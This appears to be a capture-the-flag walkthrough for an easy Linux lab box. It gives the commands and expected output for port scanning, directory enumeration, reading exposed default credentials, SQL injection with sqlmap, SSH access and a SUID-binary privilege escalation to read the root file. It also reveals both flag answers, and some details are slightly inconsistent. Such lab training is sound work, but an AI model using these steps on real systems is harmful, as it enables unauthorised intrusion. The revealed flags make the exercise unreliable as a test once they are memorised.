# BOX 01: PITSTOP - Walkthrough

Difficulty: EASY
Target: 10.10.10.1
Type: Linux

## Overview

A simple Linux box with hidden directories, default credentials, and a
SUID binary that can be exploited for root access.

## Phase 1: RECON

**Goal:** Scan the target for open ports.

**Command:**
```
nmap -sC -sV 10.10.10.1
```

**Expected output:**
```
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.9p1
80/tcp   open  http     nginx 1.24.0
443/tcp  open  ssl/http nginx 1.24.0
```

**What this means:** The target has SSH (port 22), a web server (port 80),
and HTTPS (port 443).

---

## Phase 2: ENUM

**Goal:** Find hidden directories and read the backup config file.

**Step 1 - Find directories:**
```
gobuster dir -u http://10.10.10.1 -w /usr/share/wordlists/dirb/common.txt
```

**Expected output:**
```
/admin     (Status: 200)
/backup    (Status: 200)
/uploads   (Status: 200)
```

**Step 2 - Read the backup config:**
```
cat /backup/config.ini
```

**Expected output:**
```
[database]
host = localhost
user = admin
password = admin123
```

**What you found:** Default credentials! username: admin, password: admin123

---

## Phase 3: VULN_ASSESS

**Goal:** Test the login form for SQL injection.

**Command:**
```
sqlmap -u 'http://10.10.10.1/admin/login' --data 'user=admin&pass=test' --dump
```

**Expected output:**
```
Parameter: user (GET)
    Type: boolean-based blind
    Type: error-based
    Type: time-based blind
back-end DBMS: SQLite
```

**What this means:** The login form is vulnerable to SQL injection.

---

## Phase 4: EXPLOIT

**Goal:** Gain access and read the user flag.

**Step 1 - SSH into the box:**
```
ssh admin@10.10.10.1
```

Use password: `admin123`

**Step 2 - Read the user flag:**
```
cat /home/admin/user.txt
```

**Flag:** `FLAG{d3f4ult_c0d3s_ar3_d34dly}`

---

## Phase 5: PRIVESC

**Goal:** Find and exploit a SUID binary to get root.

**Step 1 - Find SUID binaries:**
```
find / -perm -4000
```

**Expected output:**
```
/usr/bin/backup
```

**Step 2 - Use the backup binary to read root.txt:**
```
/usr/bin/backup -f /root/root.txt
```

**Flag:** `FLAG{su1d_b1n4ry_g0t_r00t}`

**Why this works:** The backup binary has the SUID bit set, meaning it runs
as root. It can read any file on the system.

---

## Phase 6: REPORT

**Goal:** Document your findings.

```
notebook add "SQLi in login form gives admin access"
notebook add "SUID /usr/bin/backup reads files as root"
notebook add "Default creds: admin:admin123"
```

Then exit the phase.

---

## Summary

| Vulnerability | Impact | Fix |
|--------------|--------|-----|
| Default credentials | Full admin access | Change passwords |
| SQL injection | Authentication bypass | Input validation |
| SUID binary | Root privilege escalation | Remove SUID bit |
